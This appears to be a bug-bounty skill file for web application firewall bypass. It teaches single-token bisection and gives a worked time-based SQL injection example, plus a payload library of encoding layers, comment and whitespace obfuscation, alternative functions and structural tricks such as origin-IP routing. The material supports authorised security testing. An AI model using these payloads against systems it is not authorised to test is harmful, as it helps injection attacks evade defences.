---
name: bb-waf-bypass
description: "Stepping around a WAF/filter blocking a confirmed payload: encoding evasion."
---

# WAF Bypass — Bug Bounty Skill

## Overview

A Web Application Firewall inspects requests and blocks those matching attack signatures. Bypassing it is
not a class of vulnerability in itself — it is a **capability** that lets another finding (SQLi, XSS,
SSRF, RCE) actually reach the application. Report it as part of the finding it unblocks.

**The productive method is to identify the blocked token, not to try a payload list.** Bulk-obfuscating
a whole payload hides which token the WAF matched, and most of your attempts will fail for reasons you
cannot see. Encode or alter one token at a time and re-test.

## Techniques & Methodology

### 1. Establish what is blocked, and how the WAF decides

Send a benign request, then the attack payload, and compare. Record the exact blocking response —
status, body, headers — because it tells you whether the WAF is signature-based, behavioural, or
reputation-based. A generic block page usually means signatures; a challenge means behavioural.

### 2. Identify the blocking token by bisection

Take a payload that is blocked, and remove or alter one element at a time:

1. Send the payload whole — confirm blocked.
2. Change the **punctuation**, not the keywords (parentheses, commas, quotes, semicolons).
3. Change case (`SeLeCt`), then whitespace (comment-as-space, newline, tab).
4. Encode one token at a time (`%2F`, `%25`, double-encoding).
5. Re-test after each single change.

A worked example where the block was **not** where anyone expected:

```
1234' AND sleep(5)                              -> blocked
1234'//and//sleep(5)                            -> failed
1234' // AND // slEEp(5)                        -> blocked
1234' %2F%2A%2A%2FAnd%2F%2A%2A%2Fsleep(5)       -> blocked
1234'%2F%2A%2A%2FAnd%2F%2A%2A%2F%0Asleep(5)     -> blocked
1234'%2F%2A%2A%2FAnd%2F%2A%2A%2F%0Asleep(5%29   -> PASSED
```

The blocking rule was triggered by the **closing parenthesis of `sleep()`**, not the space, the comment
syntax, or the word `AND`. Encoding `)` as `%29` was the whole bypass. Two lessons: test punctuation as
carefully as keywords, and change one token at a time.

### 3. Apply the encoding layers

The WAF and the application may decode a different number of times. Test each layer:

```
%27                     single URL encoding
%2527                   double encoding
&#x27;                  HTML entity
'                  Unicode escape
%u0027                  IIS-style
%c0%a7                  overlong UTF-8
```

### 4. Use the generic obfuscation levers

- **Case** — `sElEcT`, `UNION`, mixed case.
- **Whitespace** — comment-as-space (`/**/`), newline (`%0a`), tab (`%09`), vertical tab (`%0b`),
  form feed (`%0c`).
- **Comments inside keywords** — `UN/**/ION`, `SEL/**/ECT`.
- **Alternative functions** — `BENCHMARK` for `SLEEP`, `CONCAT`/`CHAR()` to break up keywords,
  `||` concatenation.
- **Alternate syntax for the same meaning** — a different but equivalent query construct.
- **Chunked encoding / request smuggling** to make the body unreadable to the inspector (see the
  request-smuggling file).
- **Parameter pollution** to place the payload in an occurrence the WAF does not inspect (see the HPP
  file).

### 5. Consider the structural bypasses rather than character tricks

- **Content-Type switching** — a payload delivered as a type the WAF does not inspect.
- **HTTP/2** — the same request over h2, where some inspectors only cover HTTP/1.1.
- **Header placement** — a payload in a header the WAF does not inspect but the app does.
- **Different endpoint** — the same function reachable on a path the WAF's rules do not cover (an
  unversioned path, a legacy route, a mobile endpoint).
- **Different host** — a sibling domain or origin IP that bypasses the edge entirely. Finding the origin
  IP (see the recon file) can route you around the WAF completely.

### 6. Confirm the finding the bypass unblocks

A WAF bypass alone is rarely payable. Its value is that the underlying vulnerability now reaches the
application — so demonstrate the actual impact (data read, script executed, command run) and mention the
bypass as the delivery detail.

## Payload / Script Library

Encoding layers:

```
%27
%2527
&#x27;
\u0027
%u0027
%c0%a7
```

Whitespace and comment variants:

```
# comment as whitespace
UN/**/ION  SEL/**/ECT  /**/OR/**/

# newline, tab, and the others
%0a   %09   %0b   %0c   %20
```

Case and keyword-splitting:

```
sElEcT   SeLeCt   UNION   un/**/ion
CONCAT(CHAR(65),CHAR(66))
```

The punctuation lesson (encoding the closing parenthesis was the bypass):

```
1234'%2F%2A%2A%2FAnd%2F%2A%2A%2F%0Asleep(5%29
```

Alternative function equivalents:

```
SLEEP(5)  ->  BENCHMARK(10000000,SHA1('x'))
OR        ->  ||
=         ->  LIKE / REGEXP / BETWEEN
```

Structural bypasses:

```
Content-Type: application/x-www-form-urlencoded   ->  application/json   ->  text/plain
HTTP/1.1  ->  HTTP/2
header placement the WAF does not inspect
legacy / unversioned / mobile endpoint paths
sibling host or origin IP that bypasses the edge
```

## Tools

- **Burp Suite** — Repeater for single-token bisection; the exact tool for this method.
- **A WAF-detection extension / `wafw00f`** — identify the product, since each has characteristic rules.
- **An encoding helper** (Burp's Hackvertor, or CyberChef) — to apply and stack encodings consistently.
- **Origin-IP discovery tooling** — to bypass the WAF entirely by reaching the origin directly.
- **The target's own error messages** — a block page usually names the product or the rule category.

## Testing Checklist

- [ ] Confirm what is blocked versus what passes, and record the blocking response shape.
- [ ] Identify the blocking token by bisection, changing one element at a time.
- [ ] Test **punctuation** (parentheses, commas, quotes), not just keywords.
- [ ] Test case, whitespace and comment-as-space.
- [ ] Test each encoding layer, including double and Unicode.
- [ ] Test alternative function equivalents.
- [ ] Test Content-Type switching and HTTP/2.
- [ ] Test header placement the WAF may not inspect.
- [ ] Test sibling endpoints, legacy paths and mobile APIs.
- [ ] Test the origin IP directly to bypass the edge.
- [ ] Demonstrate the underlying vulnerability once the payload passes.

## Notes & Edge Cases

- **A WAF bypass is not a finding on its own.** Its value is the vulnerability it unblocks — report the
  impact, with the bypass as the delivery mechanism.
- **Identify the token by bisection, not by payload lists.** Bulk obfuscation hides what is being
  matched; single-token changes tell you.
- **The blocked token is often punctuation, not a keyword.** The verified parenthesis case is the model:
  test `(`, `)`, `,`, `'` and `;` as carefully as you test `SELECT`.
- **Encoding depth depends on how many times the application decodes.** Test single, double and the
  language-specific forms in turn.
- **Structural bypasses beat character tricks when they work.** A different content type, a different
  endpoint, or the origin IP may bypass the WAF entirely rather than evading its rules.
- **Reaching the origin IP is the complete bypass.** If the origin is discoverable and unprotected, WAF
  evasion is unnecessary — check for it early.
- **Some programs discount WAF bypass findings.** Check the policy; if evasion is in scope, the value is
  in what it reaches.
- **Do not assume a block means the vulnerability is absent.** A WAF is an obstacle, not a fix — and a
  partial rule set often leaves a bypass.
